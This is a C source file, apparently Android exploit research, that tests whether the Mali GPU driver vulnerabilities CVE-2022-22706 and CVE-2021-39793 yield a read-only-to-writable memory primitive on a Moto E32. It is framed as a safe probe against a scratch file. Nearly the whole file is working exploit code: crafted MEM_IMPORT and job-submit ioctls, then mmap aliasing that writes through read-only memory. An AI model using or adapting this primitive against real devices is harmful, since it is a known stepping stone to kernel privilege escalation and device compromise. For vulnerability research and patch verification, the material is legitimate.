/*
 * mali_rorw_probe - verify the CVE-2022-22706 / CVE-2021-39793 RO->RW
 * primitive on the Moto E32 (Mali-G57, DDK r28p0, kernel 4.14).
 *
 * SAFE PROBE: the victim page is a scratch file in /data/local/tmp with mode
 * 0444.  It tries several Mali mmap offsets / import flag combinations,
 * writes one byte through the alias, restores it, and unlinks the file.
 *
 * Build:
 *   SOURCE=scripts/mali/mali_rorw_probe.c OUT=artifacts/mali_rorw_probe \
 *     ./scripts/build.sh
 */
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <poll.h>
#include <setjmp.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>

#define KBASE_IOCTL_TYPE 0x80
#define BASE_MEM_MAP_TRACKING_HANDLE (3ull << 12)
#define BASE_MEM_PROT_CPU_RD (1ull << 0)
#define BASE_MEM_PROT_CPU_WR (1ull << 1)
#define BASE_MEM_PROT_GPU_RD (1ull << 2)
#define BASE_MEM_PROT_GPU_WR (1ull << 3) /* deliberately NOT set */
#define BASE_MEM_SAME_VA     (1ull << 13)
#define BASE_MEM_IMPORT_SHARED (1ull << 18)
#define BASE_MEM_IMPORT_TYPE_USER_BUFFER 3
#define BASE_JD_REQ_CS               (1u << 1)
#define BASE_JD_REQ_EXTERNAL_RESOURCES (1u << 8)

struct kbase_ioctl_version_check { uint16_t major, minor; };
struct kbase_ioctl_set_flags { uint32_t create_flags; };
struct base_mem_import_user_buffer { uint64_t ptr, length; };
union kbase_ioctl_mem_import {
    struct { uint64_t flags, phandle; uint32_t type, padding; } in;
    struct { uint64_t flags, gpu_va, va_pages; } out;
};
union kbase_ioctl_mem_alloc {
    struct { uint64_t va_pages, commit_pages, extent, flags; } in;
    struct { uint64_t flags, gpu_va; } out;
};
struct base_external_resource { uint64_t ext_resource; };
struct base_dependency { uint8_t atom_id, dependency_type; };
struct base_jd_atom_v2 {
    uint64_t jc, udata[2], extres_list;
    uint16_t nr_extres, compat_core_req;
    struct base_dependency pre_dep[2];
    uint8_t atom_number, prio, device_nr, padding;
    uint32_t core_req;
};
struct base_jd_event_v2 { uint32_t event_code; uint8_t atom_number, _pad[3]; uint64_t udata[2]; };
struct kbase_ioctl_job_submit { uint64_t addr; uint32_t nr_atoms, stride; };

#define KBASE_IOCTL_VERSION_CHECK _IOWR(KBASE_IOCTL_TYPE, 0, struct kbase_ioctl_version_check)
#define KBASE_IOCTL_SET_FLAGS     _IOW (KBASE_IOCTL_TYPE, 1, struct kbase_ioctl_set_flags)
#define KBASE_IOCTL_JOB_SUBMIT    _IOW (KBASE_IOCTL_TYPE, 2, struct kbase_ioctl_job_submit)
#define KBASE_IOCTL_MEM_ALLOC     _IOWR(KBASE_IOCTL_TYPE, 5, union kbase_ioctl_mem_alloc)
#define KBASE_IOCTL_MEM_IMPORT    _IOWR(KBASE_IOCTL_TYPE, 22, union kbase_ioctl_mem_import)

#define PGSZ 4096
#define TESTFILE "/data/local/tmp/mali_rorw_test.bin"
#define OFF 0x100

static sigjmp_buf jb;
static volatile sig_atomic_t in_write = 0;
static void crash(int sig, siginfo_t *si, void *ctx) {
    (void)ctx;
    fprintf(stderr, "[!] signal %d at %p %s\n", sig, si->si_addr,
            in_write ? "during alias write" : "");
    if (in_write) siglongjmp(jb, 1);
    _exit(128 + sig);
}

static void pack_header(uint32_t *cl, uint32_t type, uint64_t next) {
    cl[0] = cl[1] = cl[2] = cl[3] = 0;
    cl[4] = 1 | (type << 1);
    cl[5] = 0;
    cl[6] = (uint32_t)next;
    cl[7] = (uint32_t)(next >> 32);
}

static int try_variant(int fd, void *ro_check, const char *name,
                       void *addr, off_t offset, int flags) {
    void *alias = mmap(addr, PGSZ, PROT_READ | PROT_WRITE, flags, fd, offset);
    if (alias == MAP_FAILED) {
        printf("[i] %s: mmap failed (%s)\n", name, strerror(errno));
        return 0;
    }
    unsigned char old = ((volatile unsigned char *)ro_check)[OFF];
    int ok = 0;
    in_write = 1;
    if (sigsetjmp(jb, 1) == 0) {
        ((volatile unsigned char *)alias)[OFF] = 0xa5;
        __asm__ __volatile__("dsb sy" ::: "memory");
        unsigned char now = ((volatile unsigned char *)ro_check)[OFF];
        ok = (now == 0xa5);
        printf("[i] %s: write result 0x%02x (was 0x%02x)\n", name, now, old);
        ((volatile unsigned char *)alias)[OFF] = old;
        __asm__ __volatile__("dsb sy" ::: "memory");
    } else {
        printf("[i] %s: SIGBUS on write\n", name);
    }
    in_write = 0;
    munmap(alias, PGSZ);
    return ok;
}

int main(void) {
    int fd = -1, f = -1;
    void *ro = MAP_FAILED, *ro2 = MAP_FAILED, *track = MAP_FAILED, *jc = MAP_FAILED;
    int rc = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = crash;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGSEGV, &sa, NULL);

    fd = open("/dev/mali0", O_RDWR);
    if (fd < 0) { perror("[-] open /dev/mali0"); goto out; }
    struct kbase_ioctl_version_check vc = { 999, 999 };
    ioctl(fd, KBASE_IOCTL_VERSION_CHECK, &vc);
    struct kbase_ioctl_set_flags sf = { 0 };
    if (ioctl(fd, KBASE_IOCTL_SET_FLAGS, &sf) < 0) { perror("[-] SET_FLAGS"); goto out; }
    track = mmap(NULL, PGSZ, PROT_READ | PROT_WRITE, MAP_SHARED,
                 fd, BASE_MEM_MAP_TRACKING_HANDLE);
    if (track == MAP_FAILED) { perror("[-] tracking mmap"); goto out; }

    unlink(TESTFILE);
    f = open(TESTFILE, O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (f < 0) { perror("[-] open testfile"); goto out; }
    unsigned char page[PGSZ];
    memset(page, 0x5a, sizeof(page));
    if (write(f, page, sizeof(page)) != (ssize_t)sizeof(page)) { perror("[-] write testfile"); goto out; }
    fsync(f); close(f); f = -1;
    chmod(TESTFILE, 0444);
    f = open(TESTFILE, O_RDONLY);
    if (f < 0) { perror("[-] reopen RO"); goto out; }
    ro = mmap(NULL, PGSZ, PROT_READ, MAP_PRIVATE, f, 0);
    ro2 = mmap(NULL, PGSZ, PROT_READ, MAP_PRIVATE, f, 0);
    if (ro == MAP_FAILED || ro2 == MAP_FAILED) { perror("[-] RO mmap"); goto out; }

    struct base_mem_import_user_buffer ub = {
        .ptr = (uint64_t)(uintptr_t)ro, .length = PGSZ
    };
    union kbase_ioctl_mem_import mi;
    memset(&mi, 0, sizeof(mi));
    mi.in.flags = BASE_MEM_PROT_CPU_RD | BASE_MEM_PROT_CPU_WR | BASE_MEM_PROT_GPU_RD;
    mi.in.phandle = (uint64_t)(uintptr_t)&ub;
    mi.in.type = BASE_MEM_IMPORT_TYPE_USER_BUFFER;
    if (ioctl(fd, KBASE_IOCTL_MEM_IMPORT, &mi) < 0) { perror("[-] MEM_IMPORT"); goto out; }
    printf("[i] import: gpu_va=0x%llx va_pages=%llu flags=0x%llx\n",
           (unsigned long long)mi.out.gpu_va,
           (unsigned long long)mi.out.va_pages,
           (unsigned long long)mi.out.flags);
    uint64_t cookie = mi.out.gpu_va;

    /* Try a pin-trigger job with the cookie as external resource. */
    union kbase_ioctl_mem_alloc ma;
    memset(&ma, 0, sizeof(ma));
    ma.in.flags = BASE_MEM_SAME_VA | BASE_MEM_PROT_CPU_RD | BASE_MEM_PROT_CPU_WR |
                  BASE_MEM_PROT_GPU_RD | BASE_MEM_PROT_GPU_WR;
    ma.in.va_pages = ma.in.commit_pages = 1;
    if (ioctl(fd, KBASE_IOCTL_MEM_ALLOC, &ma) == 0) {
        jc = mmap(NULL, PGSZ, PROT_READ | PROT_WRITE, MAP_SHARED, fd, (off_t)ma.out.gpu_va);
        if (jc != MAP_FAILED) {
            pack_header((uint32_t *)jc, 2, 0);
            struct { uint64_t address, type, immediate_value; } pl = { cookie, 7, 0 };
            memcpy((uint32_t *)jc + 8, &pl, sizeof(pl));
            struct base_external_resource extres = { .ext_resource = cookie };
            struct base_jd_atom_v2 atom;
            memset(&atom, 0, sizeof(atom));
            atom.jc = ma.out.gpu_va;
            atom.extres_list = (uint64_t)(uintptr_t)&extres;
            atom.nr_extres = 1;
            atom.atom_number = 1;
            atom.core_req = BASE_JD_REQ_CS | BASE_JD_REQ_EXTERNAL_RESOURCES;
            struct kbase_ioctl_job_submit js = {
                .addr = (uint64_t)(uintptr_t)&atom, .nr_atoms = 1, .stride = sizeof(atom)
            };
            if (ioctl(fd, KBASE_IOCTL_JOB_SUBMIT, &js) == 0) {
                struct pollfd pfd = { fd, POLLIN, 0 };
                if (poll(&pfd, 1, 2000) > 0) {
                    struct base_jd_event_v2 ev;
                    if (read(fd, &ev, sizeof(ev)) == (int)sizeof(ev))
                        printf("[i] pin job event=0x%x\n", ev.event_code);
                }
            } else printf("[i] pin job submit failed: %s\n", strerror(errno));
        }
    }

    int ok = 0;
    ok |= try_variant(fd, ro2, "cookie-offset", NULL, (off_t)cookie, MAP_SHARED);
    ok |= try_variant(fd, ro2, "cpuva-offset", NULL, (off_t)(uintptr_t)ro, MAP_SHARED);
    ok |= try_variant(fd, ro2, "fixed-cpuva", ro, (off_t)(uintptr_t)ro,
                      MAP_SHARED | MAP_FIXED);
    ok |= try_variant(fd, ro2, "fixed-zero", ro, 0, MAP_SHARED | MAP_FIXED);

    if (ok) { printf("[+] RO->RW CONFIRMED on this device\n"); rc = 0; }
    else printf("[-] RO->RW NOT CONFIRMED\n");

out:
    if (jc != MAP_FAILED) munmap(jc, PGSZ);
    if (ro != MAP_FAILED) munmap(ro, PGSZ);
    if (ro2 != MAP_FAILED) munmap(ro2, PGSZ);
    if (track != MAP_FAILED) munmap(track, PGSZ);
    if (f >= 0) close(f);
    if (fd >= 0) close(fd);
    unlink(TESTFILE);
    return rc;
}
